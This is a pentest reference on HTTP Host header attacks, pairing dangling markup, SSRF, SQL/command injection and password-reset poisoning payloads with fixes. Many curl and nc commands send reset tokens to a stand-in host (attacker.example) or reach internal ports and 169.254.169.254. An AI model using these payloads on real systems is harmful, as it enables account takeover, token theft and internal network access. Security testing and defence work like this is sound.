---
title: Host header attacks — Reference
brand: Host <span>header</span>
tagline: HTTP Host header reference · the name a request asks for, and who believes it
sub: One address, many sites. The request says which one it wants, and every layer reads that from a different place
---
A practical reference for testing what a server does with the **Host header** and with the
headers proxies add to pass the original name on. Use only on systems you are authorized to
test.

# Workflow

```
1. One request, written down: status, size and title of the page with the real name.
2. More sites on the same address? Walk names in Host and compare with step 1.
3. Does it believe an invented name? Look for it in links, Location, canonical tags and mail.
4. Refused? The same name in X-Forwarded-Host, Forwarded and friends, then the malformed forms.
5. Anything that mails a link, calls itself or picks data by name: that is where the header lands.
6. A proxy in front: does it connect to whatever Host says?
7. Odd characters: Host first, then X-Forwarded-Host, which no proxy cleans.
```

# The name, and who reads it

```
GET /account HTTP/1.1
Host: shop.example          <- which site, according to the client
```

| Layer | What it does with the name |
|---|---|
| Reverse proxy, CDN, load balancer | Picks a backend or a cache entry. Often checks the name, sometimes rewrites it |
| Web server | Picks a virtual host. An unknown name falls into the first or default one |
| Application | Builds absolute links (mail, redirects, canonical tags), picks a tenant, decides what is "local" |
| Anything behind | Reads `X-Forwarded-Host`, `X-Forwarded-For`, `X-Forwarded-Proto`, `X-Forwarded-Prefix` or `Forwarded`, if somebody told it to |

Two rules of thumb. A layer that **checks** the name is rarely the layer that **uses** it. And
a header a proxy is supposed to add can also be sent by the client, unless the proxy removes it.

```
# the same request under another name, without touching /etc/hosts
curl -s -H 'Host: other.example' http://203.0.113.10/
curl -s --resolve other.example:443:203.0.113.10 https://other.example/

# status, size and title in one line, to compare many names
curl -s -o /tmp/page -w '%{http_code} %{size_download} ' -H 'Host: other.example' http://203.0.113.10/; grep -o '<title>[^<]*' /tmp/page
```

# More sites on the same address {#names}

A hidden virtual host is a whole site that nobody linked to: staging, an intranet, an admin
panel, last year's copy.

```
# an invented name first: that is what "not a site" looks like
curl -s -o /dev/null -w '%{http_code} %{size_download}\n' -H 'Host: zqx-nothing.example.com' http://203.0.113.10/

# a short list by hand
for n in www mail dev test staging beta admin intranet internal old api portal vpn; do
  echo "$n $(curl -s -o /dev/null -w '%{http_code} %{size_download}' -H "Host: $n.example.com" http://203.0.113.10/)"
done

# a long one, filtering the size of the default page
ffuf -u http://203.0.113.10/ -H 'Host: FUZZ.example.com' -w subdomains.txt -fs 1532
gobuster vhost -u http://example.com --append-domain -w subdomains.txt
```

Names also come from the TLS certificate (`openssl s_client -connect host:443 | openssl x509 -noout -ext subjectAltName`),
from links and scripts on the pages already known, from DNS and from error pages.

# Only from the machine itself {#local}

"Local" is sometimes decided by the name asked for, not by where the request comes from.

```
for n in localhost localhost:80 127.0.0.1 '[::1]' 127.1 0.0.0.0 admin internal intranet; do
  echo "$n $(curl -s -o /dev/null -w '%{http_code} %{size_download}' -H "Host: $n" http://203.0.113.10/admin)"
done
```

| It still says 403 | Try |
|---|---|
| It wants an exact value | With and without the port: `localhost`, `localhost:80`, `localhost:8080` |
| It looks at the address, not the name | `X-Forwarded-For: 127.0.0.1`, `X-Real-IP`, `X-Client-IP`, `True-Client-IP`, `Forwarded: for=127.0.0.1` |
| A range is wanted | An address inside it: `X-Forwarded-For: 10.0.0.7`. With a list, try both ends: `1.2.3.4, 10.0.0.7` |
| A proxy insists on its own name | The good name in the request line and the other in Host (see the table of forms below) |

To browse a page like that, make the change in every request: a *Match and replace* rule in
Burp or Caido, or `mitmdump -p 8081 --modify-headers '/~q/Host/localhost'`.

# The link in the mail {#reset}

Applications build absolute links from the request: "forgot your password", invitations,
e-mail confirmation, magic links. If the name in that link is yours, the secret in it is
delivered to you as soon as somebody, or something, opens it.

```
# 1. with an account of your own: does the link follow the header?
curl -s -H 'Host: attacker.example' -d 'username=me' http://target.example/forgot-password

# 2. with the victim's name, pointing at a server whose log you can read
curl -s -H 'Host: attacker.example' -d 'username=victim' http://target.example/forgot-password

# 3. the token arrives in the path. It is good on the real site
curl -s -d 'token=...&password=...' http://target.example/reset-password
```

Who opens the link: the person, if the message looks right, and before them the mail
scanner, a link previewer or an antivirus gateway. One request is enough.

Not only links: `<base href>`, `<link rel=canonical>`, script and style addresses, OAuth
`redirect_uri`, the `Location` of a redirect and the "from" address of the mail.

# When Host is checked {#headers}

The proxy or the application refuses an unknown Host. The name can still arrive another way.

| Send | Why it works |
|---|---|
| `X-Forwarded-Host: attacker.example` | The framework prefers it over Host when it thinks it is behind a proxy |
| `X-Host`, `X-Forwarded-Server`, `X-HTTP-Host-Override`, `X-Original-Host` | Somebody's own code reads them |
| `Forwarded: host=attacker.example` | The standard header (RFC 7239). Often forgotten when the X- one is removed |
| `X-Forwarded-Host: attacker.example, good.example` | Some stacks take the first value and some the last |
| `GET http://good.example/path` + `Host: attacker.example` | The proxy routes by the request line, the application reads Host |
| Two `Host` lines, in both orders | Each layer picks a different one |
| A space or a tab before the second `Host:` | One layer sees a folded line, the other a header |
| `Host: good.example:80@attacker.example` | The link becomes `http://good.example:80@attacker.example/...` |
| `Host: attacker.example?good.example` · `good.example.attacker.example` | A check that only looks at the end, or at the start |
| `Host: good.example:anything` | Only the name is compared. See the port, below |
| A second request on the same connection | Only the first request of a connection is checked |

```
for k in X-Forwarded-Host X-Host X-Forwarded-Server X-HTTP-Host-Override X-Original-Host; do
  curl -s -o /dev/null -H "$k: attacker.example" -d 'username=me' http://target.example/forgot-password
done
curl -s -H 'Forwarded: for=198.51.100.7;host=attacker.example;proto=https' -d 'username=me' http://target.example/forgot-password

# the full address in the request line, another name in Host
curl -s --request-target 'http://target.example/forgot-password' -H 'Host: attacker.example' -d 'username=me' http://target.example/

# two Host lines: curl sends one, so by hand
printf 'POST /forgot-password HTTP/1.1\r\nHost: target.example\r\nHost: attacker.example\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: 11\r\nConnection: close\r\n\r\nusername=me' | nc target.example 80
```

Other headers of the same family end up in links too: `X-Forwarded-Proto` (the scheme),
`X-Forwarded-Port` and `X-Forwarded-Prefix` (a path placed right after the name).

# Only the port gets through {#port}

The name is compared and whatever follows the colon is kept. If the message is HTML, that is
room for markup: open a tag with an address in quotes and never close it. Everything up to
the next quote of the same kind, new password or token included, travels in the address
(*dangling markup*).

```
# the mail writes href="..." : close it, then open yours with the other kind of quote
X-Forwarded-Host: good.example:"><a href='//attacker.example/c?

# the mail writes href='...' : the other way round
X-Forwarded-Host: good.example:'><a href="//attacker.example/c?

# a picture loads when the message is opened, with nobody clicking
X-Forwarded-Host: good.example:"><img src='//attacker.example/c?
```

Read one of your own messages in raw form first, to see which quotes it uses and what
follows the link. Most web servers and proxies answer 400 to these characters in `Host`, and
none of them looks inside `X-Forwarded-Host`. With no room for a tag, a real port still sends
the reader to another service on the same machine: `Host: good.example:8080`.

# One session, many tenants {#tenants}

A product that gives each customer a subdomain often chooses the data by name and checks the
session separately.

```
# my session, somebody else's name
curl -s -b jar -H 'Host: other-customer.example.com' http://203.0.113.10/api/users
for k in X-Forwarded-Host X-Host X-Original-Host X-Tenant X-Tenant-Id X-Organization; do
  curl -s -o /dev/null -w "$k %{size_download}\n" -b jar -H "$k: other-customer.example.com" https://me.example.com/api/users
done
```

A size that changes is somebody else's data. It is an access control fault: the session must
say which tenant it belongs to, and the two must be compared.

# The server calls itself {#callback}

To render a PDF, a preview or a health check, the server requests one of its own addresses
and builds it from the request's name.

```
# 1. where does the call go? a listener of mine as the name
curl -s -H 'Host: attacker.example' http://target.example/status
# the request that arrives is the server's own: path, cookies, internal keys, tokens

# 2. answer it with a redirect to something internal: if the page shows the answer, it is a full SSRF
#    HTTP/1.1 302 Found
#    Location: http://127.0.0.1:8080/admin
```

What a self-call usually carries: an internal API key, a service token, a session of a
privileged user or the path of an endpoint nobody documented.

# The proxy connects to whatever Host says {#routing}

A proxy that routes on the Host header without a list of backends is an open door into the
network behind it (*routing-based SSRF*).

```
# does it? a listener of mine, and a port where nothing listens
curl -s -H 'Host: attacker.example' http://edge.example/
curl -s -o /dev/null -w '%{http_code} %{time_total}\n' -H 'Host: 127.0.0.1:1' http://edge.example/

# ports of the machine itself, then the neighbours
for p in 80 81 3000 5000 8000 8080 8443 8888 9000 9200; do
  echo "$p $(curl -s -o /dev/null -w '%{http_code} %{size_download}' -H "Host: 127.0.0.1:$p" http://edge.example/)"
done
ffuf -u http://edge.example/ -H 'Host: 192.168.0.FUZZ' -w <(seq 1 254) -mc all -fc 502,504

# then talk to it
curl -s -H 'Host: 127.0.0.1:8080' http://edge.example/admin
curl -s -H 'Host: 169.254.169.254' http://edge.example/latest/meta-data/
```

| Answer | Meaning |
|---|---|
| 502 at once | It tried and nothing listens there |
| 504 after a while | It tried, and the address does not answer or is filtered |
| The same page as always | It ignores Host for routing. Try the request line: `GET http://192.168.0.7/ HTTP/1.1` |

# The name reaches code {#code}

The name picks a customer, a theme or a folder, so it ends up in a query, a path, a template
or a command. The tests are the usual ones, in an unusual place.

```
# one quote and two; a sum in a template; a command
X-Forwarded-Host: x'
X-Forwarded-Host: x''
X-Forwarded-Host: {{7*7}}
X-Forwarded-Host: x;id

# SQL: true and false, then a UNION with as many columns as the page prints
X-Forwarded-Host: x' OR '1'='1
X-Forwarded-Host: x' UNION SELECT group_concat(sql, ' '), 'x' FROM sqlite_master-- 
X-Forwarded-Host: x' UNION SELECT table_name, column_name FROM information_schema.columns-- 

# a folder per site
X-Forwarded-Host: ../../../../etc/passwd
```

| Who reads Host first | Lets through |
|---|---|
| Apache, Tomcat | Letters, digits, dots and hyphens. Anything else is a 400 |
| nginx | Everything but spaces, `/` and `..` |
| PHP's or Node's own server, gunicorn, uvicorn | Everything |
| Any of them, in `X-Forwarded-Host` | Everything: no proxy validates it |

Without spaces: `x'or(1=1)or'1'='2` and `x'union(select(1),(2))--`. Tools that only send
payloads with spaces report "not injectable" when the proxy answered 400 to all of them.

# Putting it together {#chain}

A fixed name is not the end of it: the link still has other parts.

```
http://  intranet.example  /prefix  /reset?token=...
 scheme        name          path
   |             |             |
X-Forwarded-Proto            X-Forwarded-Prefix, X-Original-URL, X-Rewrite-URL
```

| Pasted after a fixed name | The link becomes | Goes to |
|---|---|---|
| `@attacker.example` | `http://intranet.example@attacker.example/reset?...` | attacker.example, with the name as user name |
| `.attacker.example` | `http://intranet.example.attacker.example/reset?...` | a subdomain of attacker.example |
| `:8080` | `http://intranet.example:8080/reset?...` | another service of the same machine |

A typical chain: a hidden virtual host found by its name, an address restriction answered
with `X-Forwarded-For`, and a link that leaves by whatever header still reaches it.

# Reporting and fixing

| Finding | Fix |
|---|---|
| Links built from the request | Take the site's address from configuration, never from Host or a forwarded header |
| Unknown names served | A default virtual host that answers nothing, and an allow-list of names in the application (`ALLOWED_HOSTS`, trusted hosts) |
| Forwarded headers believed | Accept them only from the proxy's address, and make the proxy overwrite them, not append |
| "Local" decided by name or header | Bind the service to loopback or check the socket's address. No header says where a request comes from |
| Tenant by name | Store the tenant in the session and compare it on every request |
| Proxy routes on Host | A fixed list of backends. Never connect to a name taken from the request |
| The name in a query or a path | It is input: bind parameters, allow-list of names |
| Mail scanners open links | Tokens that expire quickly and work once, and a confirmation step on the reset page |

In a report, show the request with the changed header, the message or page that carried the
attacker's name, and the request that reached your server with the secret in it.
